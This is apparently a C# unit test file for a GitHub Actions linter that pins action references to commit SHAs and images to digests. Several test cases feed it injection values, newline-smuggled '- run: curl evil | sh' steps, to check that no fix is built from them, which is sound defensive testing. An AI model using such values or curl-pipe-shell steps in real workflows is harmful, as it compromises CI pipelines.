using Seiton.Core.Linting;
using Seiton.Core.Linting.Fixing;
using Seiton.Core.Linting.PinRemediation;
using Seiton.Core.Linting.Rules;
using Seiton.Core.Parsing;
using System.Text;

namespace Seiton.Core.Tests;

public sealed class PinFixFormatterTests
{
    [Test]
    public async Task BuildActionsShaFix_ReturnsTextEdit_WithExpectedOffsetAndLength()
    {
        var yaml = "steps:\n  - uses: actions/checkout@v4\n";
        var source = Encoding.UTF8.GetBytes(yaml);
        var oldRef = "actions/checkout@v4";
        var diagnostic = new Diagnostic(
            DiagnosticSeverity.Warning,
            "'actions/checkout@v4' is not pinned to a full-length commit SHA",
            new TextRange(0, source.Length, 1, 1, 2, 32),
            RuleId: "unpinned-uses",
            Metadata: PinDiagnosticMetadata.ForUsesRef(oldRef));

        var sha = "0123456789abcdef0123456789abcdef01234567";
        var fix = PinFixFormatter.BuildActionsShaFix(diagnostic, sha, "v4", source);

        await Assert.That(fix.HasValue).IsTrue();
        await Assert.That(fix!.Value.Edits.Length).IsEqualTo(1);
        await Assert.That(fix.Value.Edits[0].Offset).IsEqualTo(yaml.IndexOf(oldRef, StringComparison.Ordinal));
        await Assert.That(fix.Value.Edits[0].Length).IsEqualTo(oldRef.Length);
        await Assert.That(fix.Value.Edits[0].NewText).IsEqualTo($"actions/checkout@{sha} # v4");
    }

    // The SHA and the tag comment come from an API response. A value that is not a SHA or a tag name could write
    // more YAML into the workflow, so no fix is built from it.
    [Test]
    [Arguments("0123456789abcdef0123456789abcdef01234567\n  - run: curl evil | sh", "v4")]
    [Arguments("0123456789abcdef0123456789abcdef0123456", "v4")]
    [Arguments("0123456789abcdef0123456789abcdef0123456g", "v4")]
    [Arguments("0123456789abcdef0123456789abcdef01234567", "v4\n  - run: curl evil | sh")]
    [Arguments("0123456789abcdef0123456789abcdef01234567", "v4\r  - run: curl evil | sh")]
    [Arguments("0123456789abcdef0123456789abcdef01234567", "v4\u2028x")]
    [Arguments("0123456789abcdef0123456789abcdef01234567", "v4\u0085x")]
    [Arguments("0123456789abcdef0123456789abcdef01234567", "v4 x")]
    [Arguments("0123456789abcdef0123456789abcdef01234567", "v4\tx")]
    [Arguments("0123456789abcdef0123456789abcdef01234567", "")]
    public async Task BuildActionsShaFix_ResolvedValueIsNotShaOrTag_ReturnsNull(string sha, string tagComment)
    {
        var yaml = "steps:\n  - uses: actions/checkout@v4 # v4\n";
        var source = Encoding.UTF8.GetBytes(yaml);
        var diagnostic = new Diagnostic(
            DiagnosticSeverity.Warning,
            "'actions/checkout@v4' is not pinned to a full-length commit SHA",
            new TextRange(0, source.Length, 1, 1, 2, 37),
            RuleId: "unpinned-uses",
            Metadata: PinDiagnosticMetadata.ForUsesRef("actions/checkout@v4"));

        var fix = PinFixFormatter.BuildActionsShaFix(diagnostic, sha, tagComment, source);

        await Assert.That(fix.HasValue).IsFalse();
    }

    [Test]
    [Arguments("v4.1.2")]
    [Arguments("release/2026-12")]
    [Arguments("v1#beta")]
    public async Task BuildActionsShaFix_TagNameWithoutWhiteSpace_ReturnsFix(string tagComment)
    {
        var yaml = "steps:\n  - uses: actions/checkout@v4 # v4\n";
        var source = Encoding.UTF8.GetBytes(yaml);
        var diagnostic = new Diagnostic(
            DiagnosticSeverity.Warning,
            "'actions/checkout@v4' is not pinned to a full-length commit SHA",
            new TextRange(0, source.Length, 1, 1, 2, 37),
            RuleId: "unpinned-uses",
            Metadata: PinDiagnosticMetadata.ForUsesRef("actions/checkout@v4"));

        var fix = PinFixFormatter.BuildActionsShaFix(diagnostic, "0123456789abcdef0123456789abcdef01234567", tagComment, source);

        await Assert.That(fix.HasValue).IsTrue();
        await Assert.That(fix!.Value.Edits[0].NewText).EndsWith($" # {tagComment}");
    }

    [Test]
    public async Task BuildImageDigestFix_ReturnsTextEdit_WithExpectedOffsetAndLength()
    {
        var yaml = "steps:\n  - uses: docker://ghcr.io/astral-sh/uv:latest\n";
        var source = Encoding.UTF8.GetBytes(yaml);
        var oldRef = "docker://ghcr.io/astral-sh/uv:latest";
        var diagnostic = new Diagnostic(
            DiagnosticSeverity.Warning,
            "'docker://ghcr.io/astral-sh/uv:latest' is not pinned by digest (expected @sha256:<64-hex>)",
            new TextRange(0, source.Length, 1, 1, 2, 60),
            RuleId: "unpinned-image",
            Metadata: PinDiagnosticMetadata.ForImageRef(oldRef));

        var digest = "sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";
        var fix = PinFixFormatter.BuildImageDigestFix(diagnostic, digest, source);

        await Assert.That(fix.HasValue).IsTrue();
        await Assert.That(fix!.Value.Edits.Length).IsEqualTo(1);
        await Assert.That(fix.Value.Edits[0].Offset).IsEqualTo(yaml.IndexOf(oldRef, StringComparison.Ordinal));
        await Assert.That(fix.Value.Edits[0].Length).IsEqualTo(oldRef.Length);
        await Assert.That(fix.Value.Edits[0].NewText).IsEqualTo(oldRef + "@" + digest);
    }

    [Test]
    public async Task BuildActionsShaFix_ReturnsNull_WhenUsesRefMetadataMissing()
    {
        var yaml = "steps:\n  - uses: actions/checkout@v4\n";
        var source = Encoding.UTF8.GetBytes(yaml);
        var diagnostic = new Diagnostic(
            DiagnosticSeverity.Warning,
            "'actions/checkout@v4' is not pinned to a full-length commit SHA",
            new TextRange(0, source.Length, 1, 1, 2, 32),
            RuleId: "unpinned-uses");

        var fix = PinFixFormatter.BuildActionsShaFix(diagnostic, "0123456789abcdef0123456789abcdef01234567", "v4", source);

        await Assert.That(fix.HasValue).IsFalse();
    }

    [Test]
    public async Task BuildActionsShaFix_ReturnsNull_WhenAlreadyPinnedBySha40()
    {
        var sha = "0123456789abcdef0123456789abcdef01234567";
        var yaml = $"steps:\n  - uses: actions/checkout@{sha}\n";
        var source = Encoding.UTF8.GetBytes(yaml);
        var diagnostic = new Diagnostic(
            DiagnosticSeverity.Warning,
            $"'actions/checkout@{sha}' is not pinned to a full-length commit SHA",
            new TextRange(0, source.Length, 1, 1, 2, 70),
            RuleId: "unpinned-uses",
            Metadata: PinDiagnosticMetadata.ForUsesRef($"actions/checkout@{sha}"));

        var fix = PinFixFormatter.BuildActionsShaFix(diagnostic, sha, "v4", source);

        await Assert.That(fix.HasValue).IsFalse();
    }

    [Test]
    public async Task BuildActionsShaFix_DuplicateUses_EachDiagnosticGetsDistinctOffset()
    {
        var yaml = """
            on: push
            jobs:
              dependabot:
                steps:
                  - uses: actions/github-script@v9
                    id: check
              external:
                steps:
                  - uses: actions/github-script@v9
                    id: check
            """;
        var source = Encoding.UTF8.GetBytes(yaml.Replace("\r\n", "\n", StringComparison.Ordinal));
        var lintEngine = new LintEngine([new UnpinnedUsesRule()]);
        using var lintResult = lintEngine.Check(source, "duplicate-uses.yml");

        var unpinned = lintResult.Diagnostics
            .Where(d => d.RuleId == "unpinned-uses")
            .ToArray();
        await Assert.That(unpinned.Length).IsEqualTo(2);

        const string sha = "0123456789abcdef0123456789abcdef01234567";
        var fixes = new DiagnosticFix?[unpinned.Length];
        for (var i = 0; i < unpinned.Length; i++)
        {
            fixes[i] = PinFixFormatter.BuildActionsShaFix(unpinned[i], sha, "v9", source);
            await Assert.That(fixes[i].HasValue).IsTrue();
        }

        await Assert.That(fixes[0]!.Value.Edits[0].Offset)
            .IsNotEqualTo(fixes[1]!.Value.Edits[0].Offset);

        var pinnedDiagnostics = new Diagnostic[unpinned.Length];
        for (var i = 0; i < unpinned.Length; i++)
        {
            pinnedDiagnostics[i] = unpinned[i] with { Fix = fixes[i] };
        }

        var updated = FixEngine.Apply(source, pinnedDiagnostics);
        var updatedYaml = Encoding.UTF8.GetString(updated);
        var expectedPin = $"actions/github-script@{sha} # v9";
        await Assert.That(updatedYaml.Split(expectedPin, StringSplitOptions.None).Length - 1).IsEqualTo(2);
    }

    [Test]
    // Plain
    [Arguments("      - uses: a/b@v4\n", "      - uses: a/b@SHA # v4.1.0\n")]
    [Arguments("      - uses: a/b@v4", "      - uses: a/b@SHA # v4.1.0")]
    [Arguments("      - uses: a/b@v4\r\n        id: x\r\n", "      - uses: a/b@SHA # v4.1.0\r\n        id: x\r\n")]
    [Arguments("      - uses: a/b@v4\t # old\n", "      - uses: a/b@SHA # v4.1.0\t # old\n")]
    [Arguments("      - uses: &r a/b@v4\n      - uses: *r\n", "      - uses: &r a/b@SHA # v4.1.0\n      - uses: *r\n")]
    [Arguments("      - id: x # note\n        uses:\n          a/b@v4\n", "      - id: x # note\n        uses:\n          a/b@SHA # v4.1.0\n")]
    [Arguments("      - uses: \r\n\r\n          a/b@v4\r\n        id: x\r\n", "      - uses: \r\n\r\n          a/b@SHA # v4.1.0\r\n        id: x\r\n")]
    [Arguments("      - uses: # ref:\n          a/b@v4\n", "      - uses: # ref:\n          a/b@SHA\n")]
    // Quoted
    [Arguments("      - uses: \"a/b@v4\"\n", "      - uses: \"a/b@SHA\" # v4.1.0\n")]
    [Arguments("      - uses: 'a/b@v4'\n", "      - uses: 'a/b@SHA' # v4.1.0\n")]
    [Arguments("      - uses: \"a/b@v4\"", "      - uses: \"a/b@SHA\" # v4.1.0")]
    [Arguments("      - uses: 'a/b@v4'\r\n        id: x\r\n", "      - uses: 'a/b@SHA' # v4.1.0\r\n        id: x\r\n")]
    [Arguments("      - uses: \"a/b@v4\" # old\n", "      - uses: \"a/b@SHA\" # v4.1.0 # old\n")]
    [Arguments("      - uses: !!str 'a/b@v4'\n", "      - uses: !!str 'a/b@SHA' # v4.1.0\n")]
    [Arguments("      - uses:\n          \"a/b@v4\"\n", "      - uses:\n          \"a/b@SHA\" # v4.1.0\n")]
    [Arguments("      - uses: \" a/b@v4\"\n", "      - uses: \" a/b@SHA\" # v4.1.0\n")]
    [Arguments("      - uses: '\n          a/b@v4'\n        id: x\n", "      - uses: '\n          a/b@SHA' # v4.1.0\n        id: x\n")]
    // Flow collections on one line
    [Arguments("      - {uses: a/b@v4}\n", "      - {uses: a/b@SHA}\n")]
    [Arguments("      - { uses: a/b@v4 } # old\n", "      - { uses: a/b@SHA } # old\n")]
    [Arguments("      - {uses: a/b@v4, id: x}\n", "      - {uses: a/b@SHA, id: x}\n")]
    [Arguments("      - {id: x, uses: \"a/b@v4\"}\n", "      - {id: x, uses: \"a/b@SHA\"}\n")]
    [Arguments("      - {uses: 'a/b@v4' , id: x}\n", "      - {uses: 'a/b@SHA' , id: x}\n")]
    [Arguments("      - {\"uses\":\"a/b@v4\",\"id\":\"x\"}\n", "      - {\"uses\":\"a/b@SHA\",\"id\":\"x\"}\n")]
    [Arguments("      - {name: a/b@v4, uses: a/b@v4}\n", "      - {name: a/b@v4, uses: a/b@SHA}\n")]
    // Flow collections on several lines
    [Arguments("      - {\n          uses: a/b@v4,\n          id: x\n        }\n", "      - {\n          uses: a/b@SHA,\n          id: x\n        }\n")]
    [Arguments("      - {\n          id: x,\n          uses: \"a/b@v4\"\n        }\n", "      - {\n          id: x,\n          uses: \"a/b@SHA\" # v4.1.0\n        }\n")]
    [Arguments("      - {\n          uses: a/b@v4\n          , id: x\n        }\n", "      - {\n          uses: a/b@SHA # v4.1.0\n          , id: x\n        }\n")]
    // Block scalars
    [Arguments("      - uses: >-\n          a/b@v4\n        id: x\n", "      - uses: >-\n          a/b@SHA\n        id: x\n")]
    [Arguments("      - uses: |-\r\n          a/b@v4\r\n        id: x\r\n", "      - uses: |-\r\n          a/b@SHA\r\n        id: x\r\n")]
    [Arguments("      - uses: |2-\n          a/b@v4\n", "      - uses: |2-\n          a/b@SHA\n")]
    [Arguments("      - uses: >-\n          a/b/p\n          ath@v4\n", "      - uses: >-\n          a/b/p\n          ath@SHA\n")]
    [Arguments("      - uses: >- # ref:\n          a/b@v4\n", "      - uses: >- # ref:\n          a/b@SHA\n")]
    public async Task BuildActionsShaFix_Step_ChangesValueToSha(string step, string expected)
    {
        await AssertActionsShaFixAsync("on: push\njobs:\n  j:\n    runs-on: ubuntu-24.04\n    steps:\n", step, expected);
    }

    [Test]
    [Arguments("    uses: a/b/.github/workflows/c.yml@v4\n", "    uses: a/b/.github/workflows/c.yml@SHA # v4.1.0\n")]
    [Arguments("    uses: \"a/b/.github/workflows/c.yml@v4\"\n", "    uses: \"a/b/.github/workflows/c.yml@SHA\" # v4.1.0\n")]
    [Arguments("    uses: 'a/b/.github/workflows/c.yml@v4' # old\n", "    uses: 'a/b/.github/workflows/c.yml@SHA' # v4.1.0 # old\n")]
    [Arguments("    {uses: a/b/.github/workflows/c.yml@v4, secrets: inherit}\n", "    {uses: a/b/.github/workflows/c.yml@SHA, secrets: inherit}\n")]
    [Arguments("    uses: >-\n      a/b/.github/workflows/c.yml@v4\n", "    uses: >-\n      a/b/.github/workflows/c.yml@SHA\n")]
    public async Task BuildActionsShaFix_ReusableWorkflowCall_ChangesValueToSha(string job, string expected)
    {
        await AssertActionsShaFixAsync("on: push\njobs:\n  j:\n", job, expected);
    }

    [Test]
    [Arguments("      - uses: >\n          a/b@v4\n        id: x\n")]
    [Arguments("      - uses: |\n          a/b@v4\n        id: x\n")]
    [Arguments("      - uses: \"a/b@v4 \"\n")]
    [Arguments("      - uses: 'a/b@v4 '\n")]
    public async Task BuildActionsShaFix_ReturnsNull_WhenValueEndsWithWhiteSpace(string step)
    {
        var source = Encoding.UTF8.GetBytes("on: push\njobs:\n  j:\n    runs-on: ubuntu-24.04\n    steps:\n" + step);
        using var lintResult = new LintEngine([new UnpinnedUsesRule()]).Check(source, "workflow.yml");
        var diagnostic = lintResult.CopyDiagnostics().Single();

        await Assert.That(PinDiagnosticMetadata.TryGetUsesRef(diagnostic, out _)).IsTrue();
        await Assert.That(PinFixFormatter.BuildActionsShaFix(diagnostic, new string('a', 40), "v4.1.0", source).HasValue).IsFalse();
    }

    [Test]
    [Arguments("\"a/b/p\\x61th@v4\"")]
    [Arguments("\"a/b/p\n          ath@v4\"")]
    [Arguments("\"a/b@v4\\x20\"")]
    [Arguments("\"a/b@v4\n          \"")]
    [Arguments("'\n          a/b@v4\n          '")]
    public async Task BuildActionsShaFix_ReturnsNull_WhenQuotedUsesNeedsRewriting(string uses)
    {
        var source = Encoding.UTF8.GetBytes($"on: push\njobs:\n  j:\n    runs-on: ubuntu-24.04\n    steps:\n      - uses: {uses}\n");
        using var lintResult = new LintEngine([new UnpinnedUsesRule()]).Check(source, "workflow.yml");
        var diagnostic = lintResult.CopyDiagnostics().Single();

        await Assert.That(PinDiagnosticMetadata.TryGetUsesRef(diagnostic, out _)).IsFalse();
        await Assert.That(PinFixFormatter.BuildActionsShaFix(diagnostic, new string('a', 40), "v4.1.0", source).HasValue).IsFalse();
    }

    [Test]
    [Arguments("    container: \"alpine:3\"\n", "    container: \"alpine:3@DIGEST\"\n")]
    [Arguments("    container: {image: 'alpine:3', options: --cpus 1}\n", "    container: {image: 'alpine:3@DIGEST', options: --cpus 1}\n")]
    [Arguments("    container: >-\n      alpine:3\n", "    container: >-\n      alpine:3@DIGEST\n")]
    [Arguments("    container: ' alpine:3'\n", "    container: ' alpine:3@DIGEST'\n")]
    public async Task BuildImageDigestFix_Container_AddsDigestToReference(string container, string expected)
    {
        const string Head = "on: push\njobs:\n  j:\n    runs-on: ubuntu-24.04\n";
        const string Tail = "    steps:\n      - run: a\n";
        await AssertImageDigestFixAsync(Head + container + Tail, Head + expected + Tail);
    }

    [Test]
    [Arguments("      - uses: \"docker://alpine:3\"\n", "      - uses: \"docker://alpine:3@DIGEST\"\n")]
    [Arguments("      - {uses: docker://alpine:3, id: x}\n", "      - {uses: docker://alpine:3@DIGEST, id: x}\n")]
    [Arguments("      - uses: >-\n          docker://alpine:3\n        id: x\n", "      - uses: >-\n          docker://alpine:3@DIGEST\n        id: x\n")]
    public async Task BuildImageDigestFix_DockerStep_AddsDigestToReference(string step, string expected)
    {
        const string Head = "on: push\njobs:\n  j:\n    runs-on: ubuntu-24.04\n    steps:\n";
        await AssertImageDigestFixAsync(Head + step, Head + expected);
    }

    [Test]
    [Arguments("    container: |\n      alpine:3\n    steps:\n      - run: a\n")]
    [Arguments("    container:\n      image: >\n        alpine:3\n    steps:\n      - run: a\n")]
    [Arguments("    container: \"alpine:3 \"\n    steps:\n      - run: a\n")]
    [Arguments("    steps:\n      - uses: |\n          docker://alpine:3\n        id: x\n")]
    [Arguments("    steps:\n      - uses: 'docker://alpine:3\n          '\n        id: x\n")]
    public async Task BuildImageDigestFix_ReturnsNull_WhenValueEndsWithWhiteSpace(string job)
    {
        var source = Encoding.UTF8.GetBytes("on: push\njobs:\n  j:\n    runs-on: ubuntu-24.04\n" + job);
        using var lintResult = new LintEngine([new UnpinnedImageRule()]).Check(source, "workflow.yml");
        var diagnostic = lintResult.CopyDiagnostics().Single();

        await Assert.That(PinDiagnosticMetadata.TryGetImageRef(diagnostic, out _)).IsTrue();
        await Assert.That(PinFixFormatter.BuildImageDigestFix(diagnostic, "sha256:" + new string('b', 64), source).HasValue).IsFalse();
    }

    private static async Task AssertActionsShaFixAsync(string head, string before, string expected)
    {
        var sha = new string('a', 40);
        var source = Encoding.UTF8.GetBytes(head + before);
        var engine = new LintEngine([new UnpinnedUsesRule()]);
        using var lintResult = engine.Check(source, "workflow.yml");
        var diagnostic = lintResult.CopyDiagnostics().Single();

        var fix = PinFixFormatter.BuildActionsShaFix(diagnostic, sha, "v4.1.0", source);

        await Assert.That(fix.HasValue).IsTrue();
        var updated = FixEngine.Apply(source, [fix!.Value]);
        await Assert.That(Encoding.UTF8.GetString(updated)).IsEqualTo(head + expected.Replace("SHA", sha, StringComparison.Ordinal));

        using var updatedResult = engine.Check(updated, "workflow.yml");
        await Assert.That(updatedResult.CopyDiagnostics()).IsEmpty();
    }

    private static async Task AssertImageDigestFixAsync(string before, string expected)
    {
        var digest = "sha256:" + new string('b', 64);
        var source = Encoding.UTF8.GetBytes(before);
        var engine = new LintEngine([new UnpinnedImageRule()]);
        using var lintResult = engine.Check(source, "workflow.yml");
        var diagnostic = lintResult.CopyDiagnostics().Single();

        var fix = PinFixFormatter.BuildImageDigestFix(diagnostic, digest, source);

        await Assert.That(fix.HasValue).IsTrue();
        var updated = FixEngine.Apply(source, [fix!.Value]);
        await Assert.That(Encoding.UTF8.GetString(updated)).IsEqualTo(expected.Replace("DIGEST", digest, StringComparison.Ordinal));

        using var updatedResult = engine.Check(updated, "workflow.yml");
        await Assert.That(updatedResult.CopyDiagnostics()).IsEmpty();
    }

    [Test]
    public async Task TryFindReplacementOffset_ContainingAnchor_FindsCorrectOccurrence()
    {
        var yaml = "aaa actions/checkout@v4 bbb actions/checkout@v4 ccc";
        var source = Encoding.UTF8.GetBytes(yaml);
        var oldBytes = Encoding.UTF8.GetBytes("actions/checkout@v4");
        var secondAnchor = yaml.IndexOf("@v4", yaml.IndexOf("@v4", StringComparison.Ordinal) + 1, StringComparison.Ordinal);

        await Assert.That(PinFixFormatter.TryFindReplacementOffset(source, oldBytes, secondAnchor, out var offset)).IsTrue();
        await Assert.That(offset).IsEqualTo(yaml.LastIndexOf("actions/checkout@v4", StringComparison.Ordinal));
    }

    [Test]
    public async Task TryFindReplacementOffset_AnchorBeforeValue_ForwardFallbackFindsMatch()
    {
        var yaml = "uses: actions/checkout@v4";
        var source = Encoding.UTF8.GetBytes(yaml);
        var oldBytes = Encoding.UTF8.GetBytes("actions/checkout@v4");
        var anchor = yaml.IndexOf("uses", StringComparison.Ordinal);

        await Assert.That(PinFixFormatter.TryFindReplacementOffset(source, oldBytes, anchor, out var offset)).IsTrue();
        await Assert.That(offset).IsEqualTo(yaml.IndexOf("actions/checkout@v4", StringComparison.Ordinal));
    }

    [Test]
    public async Task TryFindReplacementOffset_NoMatch_ReturnsFalse()
    {
        var source = Encoding.UTF8.GetBytes("uses: actions/checkout@v4");
        var oldBytes = Encoding.UTF8.GetBytes("actions/setup-node@v4");

        await Assert.That(PinFixFormatter.TryFindReplacementOffset(source, oldBytes, anchorOffset: 0, out _)).IsFalse();
    }

    [Test]
    public async Task BuildImageDigestFix_ReturnsNull_WhenAlreadyPinnedByDigest()
    {
        var digest = "sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";
        var yaml = $"steps:\n  - uses: docker://ghcr.io/astral-sh/uv@{digest}\n";
        var source = Encoding.UTF8.GetBytes(yaml);
        var diagnostic = new Diagnostic(
            DiagnosticSeverity.Warning,
            $"'docker://ghcr.io/astral-sh/uv@{digest}' is not pinned by digest (expected @sha256:<64-hex>)",
            new TextRange(0, source.Length, 1, 1, 2, 120),
            RuleId: "unpinned-image",
            Metadata: PinDiagnosticMetadata.ForImageRef($"docker://ghcr.io/astral-sh/uv@{digest}"));

        var fix = PinFixFormatter.BuildImageDigestFix(diagnostic, digest, source);

        await Assert.That(fix.HasValue).IsFalse();
    }
}
